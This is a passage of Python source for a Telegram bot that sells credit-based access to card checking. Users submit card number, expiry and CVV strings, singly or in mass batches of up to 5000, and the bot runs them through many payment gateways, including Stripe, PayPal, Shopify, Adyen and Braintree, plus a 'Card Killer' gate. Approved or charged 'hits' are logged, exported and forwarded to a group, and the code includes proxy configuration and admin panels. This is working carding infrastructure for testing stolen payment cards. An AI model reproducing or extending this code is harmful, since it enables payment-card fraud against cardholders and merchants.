async def cmd_cffsite(update, ctx):      await _update_setting(update, ctx, "cff_site", "CFF Site")
async def cmd_payuamount(update, ctx):   await _update_setting(update, ctx, "payu_amount", "PayU Amount", int)
async def cmd_payucurrency(update, ctx): await _update_setting(update, ctx, "payu_currency", "PayU Currency")


async def _do_check(update, ctx, runner, title, cmd_name):
    if not await _require_verified(update, ctx): return
    uid = update.effective_user.id; username = update.effective_user.username
    if is_banned(uid):
        return await safe_send(update.message,
            f"{E_('stop')} <b><i>You are banned.</i></b>\n{E_('chat')} Contact: {BUY_CONTACT}", parse_mode="HTML")
    if not is_gate_enabled(cmd_name):
        return await safe_send(update.message, f"{E_('stop')} <b><i>{title} under maintenance.</i></b>", parse_mode="HTML")
    if not has_active_plan(uid) and get_credits(uid) <= 0:
        return await safe_send(update.message, NO_CREDIT_MSG, parse_mode="HTML")
    
    raw = " ".join(ctx.args) if ctx.args else ""
    if not raw: raw = (update.message.text or "").replace(f"/{cmd_name}", "", 1).strip()
    card = extract_card(raw)
    if not card:
        return await safe_send(update.message, f"{E_('warn')} <i>Usage: /{cmd_name} 4111111111111111|01|25|123</i>", parse_mode="HTML")
    
    status = await safe_send(update.message, f"{E_('loading')} <i>Checking...</i>", parse_mode="HTML")
    try: res = await runner(uid, card)
    except Exception as e:
        return await safe_edit(status, f"{E_('cross')} <i>{esc(str(e)[:200])}</i>", parse_mode="HTML")
    if not isinstance(res, dict): res = {"outcome": "error", "message": "invalid", "card": card}
    res.setdefault("card", card)
    msg_low = str(res.get("message") or "").lower()
    for s in APPROVED_SUBSTRINGS:
        if s in msg_low:
            res["outcome"] = "approved"; break

    # Spend credit logic: if no active plan, requires and spends credit.
    if not spend_credit(uid):
         return await safe_edit(status, NO_CREDIT_MSG, parse_mode="HTML")

    cfg = user_cfg(uid); cfg["checked"] = cfg.get("checked", 0) + 1
    amount = res.get("amount") or res.get("amount_inr")
    hit = res.get("outcome") in ("charged", "approved")
    bin_data = None
    if hit:
        cfg["hits"] = cfg.get("hits", 0) + 1
        masked = logs_system.mask_card(card)
        record_hit(uid, username, title, masked, res["outcome"], res.get("message", ""), res.get("raw_response"))
        try: bin_data = await lookup_bin(card.split("|")[0][:8])
        except Exception: pass
        try:
            await log_hit(ctx, title, res.get("card", card), res["outcome"],
                          res.get("message", ""), uid, username,
                          amount=amount, bin_info=bin_data)
        except Exception as e: print(f"[HITLOG_ERR] {e}")
        try:
            await send_card_group(ctx, _format_hit_card(title, card, res, bin_data, username, uid, is_admin(uid)))
        except Exception as e: print(f"[CARDGRP_ERR] {e}")
    save_user(uid, cfg)
    txt, _ = logs_system.build_custom_log(
        gate=title, status=res.get("outcome", "error"),
        response=res.get("message", ""),
        user_link=update.effective_user.mention_html(),
        username=username or "", user_id=uid,
        card=res.get("card", card) if is_admin(uid) else "",
        amount=amount, is_admin=is_admin(uid))
    if bin_data and hit: txt += _bin_block(bin_data)
    if is_admin(uid) and cmd_name in ("shop2", "ckill") and res.get("raw_response"):
        txt = logs_system.append_raw_block(txt, res.get("raw_response"))
    await safe_edit(status, txt, parse_mode="HTML")


async def cmd_pg(update, ctx):    await _do_check(update, ctx, run_pg, "PayGlocal", "pg")
async def cmd_st(update, ctx):    await _do_check(update, ctx, run_st, "AutoStripe", "st")
async def cmd_cff(update, ctx):   await _do_check(update, ctx, run_cff, "CashfreeForms", "cff")
async def cmd_bt(update, ctx):    await _do_check(update, ctx, run_bt, "Braintree", "bt")
async def cmd_sk(update, ctx):    await _do_check(update, ctx, run_sk, "Stripe", "sk")
async def cmd_payu(update, ctx):  await _do_check(update, ctx, run_payu, "PayU", "payu")
async def cmd_pf(update, ctx):    await _do_check(update, ctx, run_pf, "PayFast", "pf")
async def cmd_shop(update, ctx):  await _do_check(update, ctx, run_shopify, "Shopify", "shop")
async def cmd_shop2(update, ctx): await _do_check(update, ctx, run_shopify2, "Shopify 2.0", "shop2")
async def cmd_ckill(update, ctx): await _do_check(update, ctx, run_cardkiller, "Card Killer", "ckill")
async def cmd_adyen(update, ctx): await _do_check(update, ctx, run_adyen, "Adyen", "adyen")
async def cmd_sta(update, ctx):   await _do_check(update, ctx, run_sta, "Stripe Auth (STA)", "sta")
async def cmd_ft(update, ctx):    await _do_check(update, ctx, run_fatzebra, "FatZebra", "ft")
async def cmd_vbv(update, ctx):   await _do_check(update, ctx, run_vbv, "VBV Lookup", "vbv")
async def cmd_bl3(update, ctx):   await _do_check(update, ctx, run_bluepay, "BluePay", "bl3")
async def cmd_str(update, ctx):   await _do_check(update, ctx, run_stripe_py, "Stripe (ForeChrist)", "str")
async def cmd_pp(update, ctx):    await _do_check(update, ctx, run_paypal_py, "PayPal (Awwatersheds)", "pp")


async def cmd_mass(update, ctx):
    if not await _require_verified(update, ctx): return
    uid = update.effective_user.id; username = update.effective_user.username
    if is_banned(uid):
        return await safe_send(update.message, f"{E_('stop')} <i>You are banned.</i>", parse_mode="HTML")
    if not has_active_plan(uid) and get_credits(uid) <= 0:
        return await safe_send(update.message, NO_CREDIT_MSG, parse_mode="HTML")
    
    raw = " ".join(ctx.args) if ctx.args else ""
    if not raw: raw = (update.message.text or "").replace("/mass", "", 1).strip()
    card = extract_card(raw)
    if not card:
        return await safe_send(update.message, f"{E_('warn')} <i>Usage: /mass 4111111111111111|01|25|123</i>", parse_mode="HTML")
    
    active_runners = {k: v for k, v in RUNNERS.items() if is_gate_enabled(k)}
    if not active_runners:
        return await safe_send(update.message, f"{E_('stop')} <i>All gates under maintenance.</i>", parse_mode="HTML")
    
    status = await safe_send(update.message, f"{E_('loading')} <i>Checking all gates...</i>", parse_mode="HTML")
    tasks = {k: asyncio.create_task(r(uid, card)) for k, (r, _t) in active_runners.items()}
    results = {}
    for key, t in tasks.items():
        try:
            r = await t
            r = r if isinstance(r, dict) else {"outcome": "error", "message": "invalid", "card": card}
        except Exception as e:
            r = {"outcome": "error", "message": str(e)[:120], "card": card}
        r.setdefault("card", card); results[key] = r
        
    if not spend_credit(uid):
         return await safe_edit(status, NO_CREDIT_MSG, parse_mode="HTML")

    hits = sum(1 for r in results.values() if r.get("outcome") in ("charged", "approved"))
    cfg = user_cfg(uid); cfg["checked"] += len(results); cfg["hits"] += hits; save_user(uid, cfg)
    if hits:
        masked = logs_system.mask_card(card)
        for key, r in results.items():
            if r.get("outcome") in ("charged", "approved"):
                record_hit(uid, username, active_runners[key][1], masked, r["outcome"], r.get("message", ""))
                try:
                    await log_hit(ctx, active_runners[key][1], card, r["outcome"],
                                  r.get("message",""), uid, username,
                                  amount=r.get("amount") or r.get("amount_inr"))
                except Exception as e: print(f"[MASS_LOG_ERR] {e}")
    lines = [
        f"{E_('chart')} <b><i>MASS RESULT</i></b> — <code>{esc(card)}</code>",
        "━━━━━━━━━━━━━━━━━━━━",
        f"{E_('fire')} <b>Gates:</b> <i>{len(results)}</i> | <b>Hits:</b> <i>{hits}</i>",
        "━━━━━━━━━━━━━━━━━━━━",
    ]
    for key, r in results.items():
        lines.append(logs_system.build_mass_custom(
            gate=active_runners[key][1], card=card,
            outcome=r.get("outcome", "error"),
            response=r.get("message", ""),
            amount=r.get("amount") or r.get("amount_inr"),
            raw=None, show_raw=False))
        lines.append("━━━━━━━━━━━━━━━━━━━━")
    text = "\n".join(lines)
    if len(text) > 4000: text = text[:3990] + "\n…"
    try: await safe_edit(status, text, parse_mode="HTML")
    except Exception: await safe_edit(status, "⚠️ Error formatting mass result.")


def _parse_mass_cards(ctx_args, raw_text, cmd):
    cards = []
    raw = " ".join(ctx_args) if ctx_args else ""
    if not raw: raw = (raw_text or "").replace(f"/{cmd}", "", 1).strip()
    parts = [p for p in re.split(r"[\s\n]+", raw) if p]
    for p in parts:
        c = extract_card(p)
        if c: cards.append(c)
    return cards


async def _do_mass(update, ctx, runner, title, gate_key):
    if not await _require_verified(update, ctx): return
    uid = update.effective_user.id
    if is_banned(uid):
        return await safe_send(update.message, f"{E_('stop')} <b><i>You are banned.</i></b>", parse_mode="HTML")
    if not is_gate_enabled(gate_key):
        return await safe_send(update.message, f"{E_('stop')} <b><i>{title} mass maintenance.</i></b>", parse_mode="HTML")
    if not has_active_plan(uid) and get_credits(uid) <= 0:
        return await safe_send(update.message, NO_CREDIT_MSG, parse_mode="HTML")
        
    cards = _parse_mass_cards(ctx.args, update.message.text, f"mass{gate_key}")
    if update.message.reply_to_message and update.message.reply_to_message.document:
        doc = update.message.reply_to_message.document
        try:
            f = await ctx.bot.get_file(doc.file_id)
            raw = await f.download_as_bytearray()
            text = raw.decode("utf-8", errors="ignore")
            for line in text.splitlines():
                c = extract_card(line.strip())
                if c: cards.append(c)
        except Exception as e:
            return await safe_send(update.message, f"{E_('cross')} <i>File failed: {esc(str(e)[:120])}</i>", parse_mode="HTML")
    seen = set(); uniq = []
    for c in cards:
        if c not in seen: seen.add(c); uniq.append(c)
    cards = uniq
    if not cards:
        return await safe_send(update.message,
            f"{E_('warn')} <i>No valid cards found.</i>",
            parse_mode="HTML")
    if len(cards) == 1:
        return await _do_check(update, ctx, runner, title, gate_key)
    if not is_admin(uid) and len(cards) > 5000:
        return await safe_send(update.message,
            f"{E_('stop')} <b><i>Too Many Cards</i></b>\n"
            f"<i>Max</i> <code>5000</code> <i>per run for users.</i>\n"
            f"<i>You sent:</i> <code>{len(cards)}</code>",
            parse_mode="HTML")
    
    # Bulk spend logic
    if not has_active_plan(uid):
        # If no plan, check if they have enough credits for the whole batch
        if get_credits(uid) < len(cards):
            return await safe_send(update.message,
                f"{E_('stop')} <b><i>Not Enough Credits</i></b>\n"
                f"<i>Need:</i> <code>{len(cards)}</code> | <i>Have:</i> <code>{get_credits(uid)}</code>\n"
                f"{E_('gift')} <b>Buy:</b> {BUY_CONTACT}", parse_mode="HTML")
        
        # Deduct credits upfront
        with _DB_LOCK:
            u = user_cfg(uid)
            u["credits"] = max(0, int(u.get("credits", 0)) - len(cards))
            save_user(uid, u)
            
    if not MASS:
        return await safe_send(update.message, f"{E_('warn')} <i>mass_checker.py missing</i>", parse_mode="HTML")
    await MASS.run_mass(update, ctx, gate_key, runner, title, cards, is_admin(uid))


async def cmd_masspayu(update, ctx):    await _do_mass(update, ctx, run_payu, "PayU", "payu")
async def cmd_masspg(update, ctx):      await _do_mass(update, ctx, run_pg, "PayGlocal", "pg")
async def cmd_massst(update, ctx):      await _do_mass(update, ctx, run_st, "AutoStripe", "st")
async def cmd_masssk(update, ctx):      await _do_mass(update, ctx, run_sk, "Stripe", "sk")
async def cmd_massshop(update, ctx):    await _do_mass(update, ctx, run_shopify, "Shopify", "shop")
async def cmd_massshop2(update, ctx):   await _do_mass(update, ctx, run_shopify2, "Shopify 2.0", "shop2")
async def cmd_massckill(update, ctx):   await _do_mass(update, ctx, run_cardkiller, "Card Killer", "ckill")
async def cmd_masscff(update, ctx):     await _do_mass(update, ctx, run_cff, "CashfreeForms", "cff")
async def cmd_massbt(update, ctx):      await _do_mass(update, ctx, run_bt, "Braintree", "bt")
async def cmd_masspf(update, ctx):      await _do_mass(update, ctx, run_pf, "PayFast", "pf")
async def cmd_massadyen(update, ctx):   await _do_mass(update, ctx, run_adyen, "Adyen", "adyen")
async def cmd_masssta(update, ctx):     await _do_mass(update, ctx, run_sta, "Stripe Auth", "sta")
async def cmd_massft(update, ctx):      await _do_mass(update, ctx, run_fatzebra, "FatZebra", "ft")
async def cmd_massvbv(update, ctx):     await _do_mass(update, ctx, run_vbv, "VBV", "vbv")
async def cmd_massbl3(update, ctx):     await _do_mass(update, ctx, run_bluepay, "BluePay", "bl3")


def admin_kb():
    return InlineKeyboardMarkup([
        [btn_primary("Stats", callback_data="adm_stats"),
         btn_primary("Users", callback_data="adm_users")],
        [btn_success("Gen Code", callback_data="adm_gen"),
         btn_warn("Broadcast", callback_data="adm_bc")],
        [btn_primary("Plans", callback_data="adm_plans"),
         btn_primary("Invoices", callback_data="adm_invoices")],
        [btn_primary("Sites", callback_data="adm_sites"),
         btn_primary("Shopify", callback_data="adm_shopify")],
        [btn_success("Auto-Hits", callback_data="adm_hits"),
         btn_primary("Hits File", callback_data="adm_hitsfile")],
        [btn_warn("Gates Maint", callback_data="adm_maint"),
         btn_primary("Codes", callback_data="adm_codes")],
        [btn_danger("Reset Stats", callback_data="adm_reset"),
         btn_primary("Gate Info", callback_data="adm_gates")],
        [btn_warn("Reset User", callback_data="adm_resetuser"),
         btn_primary("Proxy Cfg", callback_data="adm_proxycfg")],
        [btn_success("Gift Credits", callback_data="adm_giftcredits"),
         btn_danger("Banned List", callback_data="adm_banned")],
    ])


async def cmd_admin(update, ctx):
    if not is_admin(update.effective_user.id):
        return await safe_send(update.message, f"{E_('cross')} <i>Admin only</i>", parse_mode="HTML")
    await safe_send(update.message, f"{E_('OWNER')} <b><i>ADMIN PANEL</i></b>", parse_mode="HTML", reply_markup=admin_kb())


async def admin_callback(update, ctx):
    q = update.callback_query
    if not is_admin(q.from_user.id):
        return await q.answer("❌ Admin only", show_alert=True)
    await q.answer(); data = q.data
    try:
        if data == "adm_stats":
            db = load_db(); codes = systems.load_codes(); plans = _load_plans_safe()
            invs = systems.load_invoices(); hits = load_hits()
            total_credits = sum(int(u.get("credits", 0)) for u in db["users"].values())
            banned_count = sum(1 for u in db["users"].values() if u.get("banned"))
            txt = (f"{E_('chart')} <b><i>STATS</i></b>\n━━━━━━━━━━━━━━━━━━━━\n"
                   f"{E_('user')} Users: <b>{len(db['users'])}</b>\n"
                   f"{E_('star')} Plans: <b>{len(plans)}</b>\n"
                   f"{E_('gift')} Codes: <b>{len(codes)}</b>\n"
                   f"{E_('chat')} Invoices: <b>{len(invs)}</b>\n"
                   f"{E_('fire')} Hits: <b>{len(hits)}</b>\n"
                   f"{E_('stop')} Banned: <b>{banned_count}</b>\n"
                   f"{E_('gem')} Credits: <b>{total_credits:,}</b>")
            await safe_edit(q.message, txt, parse_mode="HTML", reply_markup=admin_kb())
        elif data == "adm_users":
            users = sorted(load_db()["users"].values(), key=lambda x: x.get("joined", 0), reverse=True)[:30]
            lines = [f"{E_('user')} <b><i>USERS</i></b>", "━━━━━━━━━━━━━━━━━━━━"]
            for u in users:
                mark = E_('check') if has_active_plan(u['id']) else E_('cross')
                ban = " 🚫" if u.get("banned") else ""
                lines.append(f"{mark}{ban} <code>{u['id']}</code> — <i>{u.get('plan','free')}</i> "
                             f"(hits: {u.get('hits',0)}, cr: {int(u.get('credits',0)):,})")
            await safe_edit(q.message, "\n".join(lines), parse_mode="HTML", reply_markup=admin_kb())
        elif data == "adm_plans":
            await safe_edit(q.message, PRICING_TEXT, parse_mode="HTML", reply_markup=admin_kb())
        elif data == "adm_invoices":
            recent = sorted(systems.load_invoices().values(), key=lambda x: x["created"], reverse=True)[:10]
            lines = [f"{E_('bolt')} <b><i>INVOICES</i></b>", "━━━━━━━━━━━━━━━━━━━━"]
            for inv in recent:
                lines.append(f"<code>{inv['id']}</code>\n👤 {inv['user_id']} → {esc(inv['plan_name'])}\n💰 <i>{esc(str(inv['price']))}</i> ({inv['kind']})")
            await safe_edit(q.message, "\n".join(lines), parse_mode="HTML", reply_markup=admin_kb())
        elif data == "adm_sites":
            lines = [f"{E_('globe')} <b><i>ALL SITES</i></b>", "━━━━━━━━━━━━━━━━━━━━"]
            for k, s in SITE_CATALOG_ADMIN.items():
                lines.append(f"{E_('gate')} <b>{s['name']}</b> — <code>{s['cmd']}</code>\n  amount: <i>{s['amount']}</i>\n━━━━━━━━━━━━━━━━━━━━")
            await safe_edit(q.message, "\n".join(lines), parse_mode="HTML", reply_markup=admin_kb())
        elif data == "adm_shopify":
            db = load_db(); sites = load_shopify_sites()
            txt = (f"{E_('box')} <b><i>SHOPIFY CONFIG</i></b>\n━━━━━━━━━━━━━━━━━━━━\n"
                   f"<b>Sites:</b> <i>{len(sites)}</i>\n"
                   f"<b>Proxy:</b> <code>{esc(db['settings'].get('shopify_proxy') or '(none)')}</code>\n"
                   f"<b>Next idx:</b> <i>{db['settings'].get('shopify_ep_index',0)}</i>")
            await safe_edit(q.message, txt, parse_mode="HTML", reply_markup=admin_kb())
        elif data == "adm_hits":
            hits = load_hits()
            if not hits:
                return await safe_edit(q.message, f"{E_('fire')} <b><i>No hits yet.</i></b>", parse_mode="HTML", reply_markup=admin_kb())
            lines = [f"{E_('fire')} <b><i>RECENT HITS</i></b>", "━━━━━━━━━━━━━━━━━━━━"]
            for h in hits[-8:][::-1]:
                mark = E_('check') if h['outcome']=='charged' else E_('fire')
                lines.append(f"{mark} — <b>{esc(h['gate'])}</b>\n"
                             f"{E_('user')} {h['username'] or h['user_id']}\n"
                             f"{E_('cc')} <code>{esc(h['card'])}</code>\n"
                             f"{E_('chat')} <i>{esc(h['message'][:100])}</i>\n"
                             "━━━━━━━━━━━━━━━━━━━━")
            await safe_edit(q.message, "\n".join(lines)[:4000], parse_mode="HTML", reply_markup=admin_kb())
        elif data == "adm_hitsfile":
            hits = load_hits()
            if not hits:
                return await safe_edit(q.message, f"{E_('warn')} <i>Empty.</i>", parse_mode="HTML", reply_markup=admin_kb())
            fname = f"hits_export_{int(time.time())}.txt"
            try:
                with open(fname, "w", encoding="utf-8") as f:
                    for h in hits:
                        f.write(f"{h['gate']} | {h['outcome']} | {h['card']} | {h['user_id']} | {h.get('username','')} | {h['message']}\n")
                with open(fname, "rb") as f:
                    await q.message.reply_document(document=f, filename=fname,
                                                   caption=f"{E_('box')} <b>{len(hits)} hits exported</b>",
                                                   parse_mode="HTML")
                os.remove(fname)
            except Exception as e: print(f"[HITSFILE_ERR] {e}")
            await q.answer("Sent")
        elif data == "adm_maint":
            gates = list(SITE_CATALOG_ADMIN.keys())
            buttons = []; row = []
            for g in gates:
                st = "🟢" if is_gate_enabled(g) else "🔴"
                row.append(InlineKeyboardButton(f"{st} {g.upper()}", callback_data=f"toggle_gate_{g}"))
                if len(row) == 3: buttons.append(row); row = []
            if row: buttons.append(row)
            buttons.append([btn_back("Back", callback_data="adm_stats")])
            await safe_edit(q.message, f"{E_('warn')} <b><i>GATE MAINTENANCE</i></b>\n<i>Tap to toggle:</i>",
                            parse_mode="HTML", reply_markup=InlineKeyboardMarkup(buttons))
        elif data.startswith("toggle_gate_"):
            g = data.replace("toggle_gate_", "")
            db = load_db(); curr = db["settings"]["maintenance"].get(g, False)
            db["settings"]["maintenance"][g] = not curr; save_db(db)
            gates = list(SITE_CATALOG_ADMIN.keys())
            buttons = []; row = []
            for gate in gates:
                st = "🟢" if is_gate_enabled(gate) else "🔴"
                row.append(InlineKeyboardButton(f"{st} {gate.upper()}", callback_data=f"toggle_gate_{gate}"))
                if len(row) == 3: buttons.append(row); row = []
            if row: buttons.append(row)
            buttons.append([btn_back("Back", callback_data="adm_stats")])
            new_state = "🔴 OFF" if not curr else "🟢 ON"
            await safe_edit(q.message, f"{E_('warn')} <b><i>GATE MAINTENANCE</i></b>\n<b>{g.upper()}</b> is now <i>{new_state}</i>.",
                            parse_mode="HTML", reply_markup=InlineKeyboardMarkup(buttons))
        elif data == "adm_codes":
            codes = systems.load_codes()
            used = sum(1 for c in codes.values() if c.get("used_by"))
            await safe_edit(q.message,
                f"{E_('list')} <b><i>CODES</i></b>\n"
                "━━━━━━━━━━━━━━━━━━━━\n"
                f"Total: <b>{len(codes)}</b>\nUsed: <b>{used}</b>\nUnused: <b>{len(codes)-used}</b>",
                parse_mode="HTML", reply_markup=admin_kb())
        elif data == "adm_gates":
            lines = [f"{E_('gate')} <b><i>GATE INFO</i></b>", "━━━━━━━━━━━━━━━━━━━━"]
            for k, s in SITE_CATALOG_ADMIN.items():
                lines.append(f"<b>{s['name']}</b>\n  cmd: <code>{s['cmd']}</code>\n  amt: <i>{s['amount']}</i>")
            await safe_edit(q.message, "\n".join(lines), parse_mode="HTML", reply_markup=admin_kb())
        elif data == "adm_reset":
            await safe_edit(q.message, f"{E_('refresh')} <b><i>Reset all stats?</i></b>", parse_mode="HTML",
                            reply_markup=InlineKeyboardMarkup([[btn_danger("Yes", callback_data="adm_reset_confirm"),
                                                               btn_back("No", callback_data="adm_stats")]]))
        elif data == "adm_reset_confirm":
            db = load_db()
            for u in db["users"].values(): u["checked"] = 0; u["hits"] = 0
            save_db(db)
            await safe_edit(q.message, f"{E_('check')} <b><i>Stats reset.</i></b>", parse_mode="HTML", reply_markup=admin_kb())
        elif data == "adm_gen":
            await safe_edit(q.message,
                f"{E_('gift')} <b>Usage:</b>\n"
                f"<code>/gencode &lt;plan_id&gt; &lt;days&gt; &lt;count&gt; [hours] [amount] [uid]</code>\n\n"
                f"<i>Plans:</i> <code>{', '.join(_load_plans_safe().keys())}</code>",
                parse_mode="HTML", reply_markup=admin_kb())
        elif data == "adm_bc":
            await safe_edit(q.message, f"{E_('chat')} <b>Usage:</b> <code>/broadcast your message</code>",
                            parse_mode="HTML", reply_markup=admin_kb())
        elif data == "adm_resetuser":
            await safe_edit(q.message,
                f"{E_('refresh')} <b>Usage:</b> <code>/resetuser &lt;uid&gt;</code>\n"
                "<i>Resets checked/hits for that user.</i>",
                parse_mode="HTML", reply_markup=admin_kb())
        elif data == "adm_proxycfg":
            db = load_db()
            await safe_edit(q.message,
                f"{E_('globe')} <b><i>PROXY CONFIG</i></b>\n"
                f"<b>Shopify/CK Proxy:</b> <code>{esc(db['settings'].get('shopify_proxy') or '(none)')}</code>\n\n"
                f"<i>Usage:</i> <code>/setproxy host:port:user:pass</code>\n"
                f"<i>Clear:</i> <code>/setproxy clear</code>",
                parse_mode="HTML", reply_markup=admin_kb())
        elif data == "adm_giftcredits":
            await safe_edit(q.message,
                f"{E_('gift')} <b><i>GIFT CREDITS</i></b>\n"
                "━━━━━━━━━━━━━━━━━━━━\n"
                f"<b>Usage:</b>\n"
                f"<code>/giftcredits &lt;uid&gt; &lt;amount&gt;</code>\n\n"
                f"<i>Example:</i>\n"
                f"<code>/giftcredits 123456789 500</code>\n"
                "━━━━━━━━━━━━━━━━━━━━",
                parse_mode="HTML", reply_markup=admin_kb())
        elif data == "adm_banned":
            users = load_db()["users"]
            banned = [(u["id"], u) for u in users.values() if u.get("banned")]
            if not banned:
                txt = f"{E_('check')} <i>No banned users.</i>"
            else:
                lines = [f"{E_('stop')} <b><i>BANNED</i></b>", "━━━━━━━━━━━━━━━━━━━━"]
                for uid_, u in banned[:50]:
                    lines.append(f"<code>{uid_}</code> — <i>{esc(str(u.get('plan','free')))}</i>")
                txt = "\n".join(lines)
            await safe_edit(q.message, txt, parse_mode="HTML", reply_markup=admin_kb())
    except Exception as e:
        print(f"[ADMIN_CB_ERR] {e}")
        traceback.print_exc()


async def cmd_giftcredits(update, ctx):
    if not is_admin(update.effective_user.id): return
    if len(ctx.args) < 2:
        return await safe_send(update.message,
            f"{E_('warn')} <b>Usage:</b> <code>/giftcredits &lt;uid&gt; &lt;amount&gt;</code>",
            parse_mode="HTML")
    try:
        target = int(ctx.args[0]); amount = int(ctx.args[1])
    except ValueError:
        return await safe_send(update.message, f"{E_('cross')} <i>Invalid numbers.</i>", parse_mode="HTML")
    if amount <= 0:
        return await safe_send(update.message, f"{E_('cross')} <i>Amount must be positive.</i>", parse_mode="HTML")
    if not get_user(target):
        return await safe_send(update.message, f"{E_('cross')} <i>User not found.</i>", parse_mode="HTML")
    new_bal = add_credits(target, amount)
    await safe_send(update.message,
        f"{E_('check')} <b><i>CREDITS GIFTED</i></b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"{E_('user')} <b>To:</b> <code>{target}</code>\n"
        f"{E_('gift')} <b>Amount:</b> <i>{amount:,}</i>\n"
        f"{E_('gem')} <b>New Balance:</b> <i>{new_bal:,}</i>",
        parse_mode="HTML")
    try:
        await ctx.bot.send_message(target,
            f"{E_('gift')} <b><i>Credits Received!</i></b>\n"
            f"{E_('cc')} <b>+{amount:,} credits</b>\n"
            f"{E_('gem')} <b>Balance:</b> <i>{new_bal:,}</i>",
            parse_mode="HTML")
    except Exception: pass


async def cmd_mention(update, ctx):
    if not is_admin(update.effective_user.id): return
    if len(ctx.args) < 2:
        return await safe_send(update.message,
            f"{E_('warn')} <b>Usage:</b> <code>/mention &lt;uid&gt; &lt;message&gt;</code>",
            parse_mode="HTML")
    try: target = int(ctx.args[0])
    except ValueError:
        return await safe_send(update.message, f"{E_('cross')} <i>Invalid uid.</i>", parse_mode="HTML")
    msg = " ".join(ctx.args[1:])
    if not get_user(target):
        return await safe_send(update.message, f"{E_('cross')} <i>User not found.</i>", parse_mode="HTML")
    mention = f'<a href="tg://user?id={target}">{esc(str(target))}</a>'
    txt = (f"{E_('chat')} <b><i>MESSAGE FROM ADMIN</i></b>\n"
           "━━━━━━━━━━━━━━━━━━━━\n"
           f"{E_('user')} <b>To:</b> {mention}\n\n"
           f"{esc(msg)}\n"
           "━━━━━━━━━━━━━━━━━━━━")
    try: await ctx.bot.send_message(update.effective_chat.id, txt, parse_mode="HTML")
    except Exception as e:
        return await safe_send(update.message, f"{E_('cross')} <i>{esc(str(e)[:120])}</i>", parse_mode="HTML")
    try: await ctx.bot.send_message(target, txt, parse_mode="HTML")
    except Exception as e: print(f"[MENTION_DM_ERR] {e}")


async def cmd_giftplan(update, ctx):
    if not is_admin(update.effective_user.id): return
    if len(ctx.args) < 2:
        return await safe_send(update.message,
            f"{E_('warn')} <b>Usage:</b> <code>/giftplan &lt;uid&gt; &lt;plan&gt;</code>",
            parse_mode="HTML")
    target = None; plan_id = None
    if len(ctx.args) >= 2 and ctx.args[0].lstrip("-").isdigit():
        try: target = int(ctx.args[0])
        except ValueError: target = None
        plan_id = ctx.args[1].lower()
    elif update.message.reply_to_message:
        target = update.message.reply_to_message.from_user.id
        plan_id = ctx.args[0].lower()
    if not target or not plan_id:
        return await safe_send(update.message, f"{E_('warn')} <i>Provide uid or reply to the user.</i>", parse_mode="HTML")
    plans = _load_plans_safe()
    if plan_id not in plans:
        return await safe_send(update.message,
            f"{E_('cross')} <i>Unknown plan.</i>\n<i>Plans:</i> <code>{', '.join(plans.keys())}</code>",
            parse_mode="HTML")
    p = plans[plan_id]; u = user_cfg(target)
    u["plan"] = plan_id
    u["expiry"] = max(u.get("expiry", 0), time.time()) + p["days"] * 86400
    save_user(target, u)
    inv = systems.new_invoice(target, plan_id, p, kind="gift")
    mention = f'<a href="tg://user?id={target}">{target}</a>'
    await safe_send(update.message,
        f"{E_('check')} <b><i>PLAN GIFTED</i></b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"{E_('user')} <b>To:</b> {mention}\n"
        f"{E_('star')} <b>Plan:</b> {plan_emoji(p['name'])} {esc(p['name'])}\n"
        f"{E_('hourglass')} <b>Days:</b> <i>{p['days']}</i>\n"
        f"{E_('bolt')} <b>Invoice:</b> <code>{inv['id']}</code>",
        parse_mode="HTML")
    try:
        await ctx.bot.send_message(target,
            f"{E_('gift')} <b><i>PLAN GIFTED!</i></b>\n"
            f"{E_('star')} <b>{esc(p['name'])}</b> — <i>{p['days']} days</i>\n"
            f"{E_('cc')} <b>Credits:</b> <i>{u.get('credits',0):,}</i>",
            parse_mode="HTML")
    except Exception as e: print(f"[GIFTPLAN_DM_ERR] {e}")


async def cmd_warn(update, ctx):
    if not is_admin(update.effective_user.id): return
    target = None; reason = ""
    if ctx.args and ctx.args[0].lstrip("-").isdigit():
        try: target = int(ctx.args[0])
        except ValueError: target = None
        reason = " ".join(ctx.args[1:])
    elif update.message.reply_to_message:
        target = update.message.reply_to_message.from_user.id
        reason = " ".join(ctx.args)
    if not target:
        return await safe_send(update.message,
            f"{E_('warn')} <b>Usage:</b> <code>/warn &lt;uid&gt; &lt;reason&gt;</code>",
            parse_mode="HTML")
    if target == OWNER_ID or target in ADMIN_IDS:
        return await safe_send(update.message, f"{E_('stop')} <i>Can't warn staff.</i>", parse_mode="HTML")
    u = user_cfg(target)
    u["warns"] = int(u.get("warns", 0)) + 1
    warns = u["warns"]
    if warns >= 3: u["banned"] = True
    save_user(target, u)
    mention = f'<a href="tg://user?id={target}">{target}</a>'
    await safe_send(update.message,
        f"{E_('warn')} <b><i>WARN {warns}/3</i></b>\n"
        f"{E_('user')} {mention}\n"
        f"{E_('chat')} <i>{esc(reason or '-')}</i>"
        + ("\n\n" + f"{E_('stop')} <b>User banned (3/3).</b>" if warns >= 3 else ""),
        parse_mode="HTML")
    try:
        await ctx.bot.send_message(target,
            f"{E_('warn')} <b>Warning {warns}/3</b>\n"
            f"{E_('chat')} <i>{esc(reason or '-')}</i>\n\n"
            + (f"{E_('stop')} <b>You are banned.</b>\nContact: {BUY_CONTACT}" if warns >= 3
               else "Further violations will lead to a ban."),
            parse_mode="HTML")
    except Exception as e: print(f"[WARN_DM_ERR] {e}")


async def cmd_ban(update, ctx):
    if not can_ban(update.effective_user.id): return
    target = None
    if ctx.args:
        try: target = int(ctx.args[0])
        except ValueError: target = None
    elif update.message.reply_to_message:
        target = update.message.reply_to_message.from_user.id
    if not target:
        return await safe_send(update.message,
            f"{E_('warn')} <i>Usage: /ban &lt;uid&gt;</i>", parse_mode="HTML")
    if target == OWNER_ID:
        return await safe_send(update.message, f"{E_('stop')} <i>Can't ban the owner.</i>", parse_mode="HTML")
    if target in ADMIN_IDS:
        return await safe_send(update.message, f"{E_('stop')} <i>Can't ban another admin.</i>", parse_mode="HTML")
    set_banned(target, True)
    await safe_send(update.message, f"{E_('check')} <b>Banned</b> <code>{target}</code>", parse_mode="HTML")
    try:
        await ctx.bot.send_message(target,
            f"{E_('stop')} <b>You have been banned.</b>\nContact: {BUY_CONTACT}",
            parse_mode="HTML")
    except Exception: pass


async def cmd_unban(update, ctx):
    if not can_ban(update.effective_user.id): return
    target = None
    if ctx.args:
        try: target = int(ctx.args[0])
        except ValueError: target = None
    elif update.message.reply_to_message:
        target = update.message.reply_to_message.from_user.id
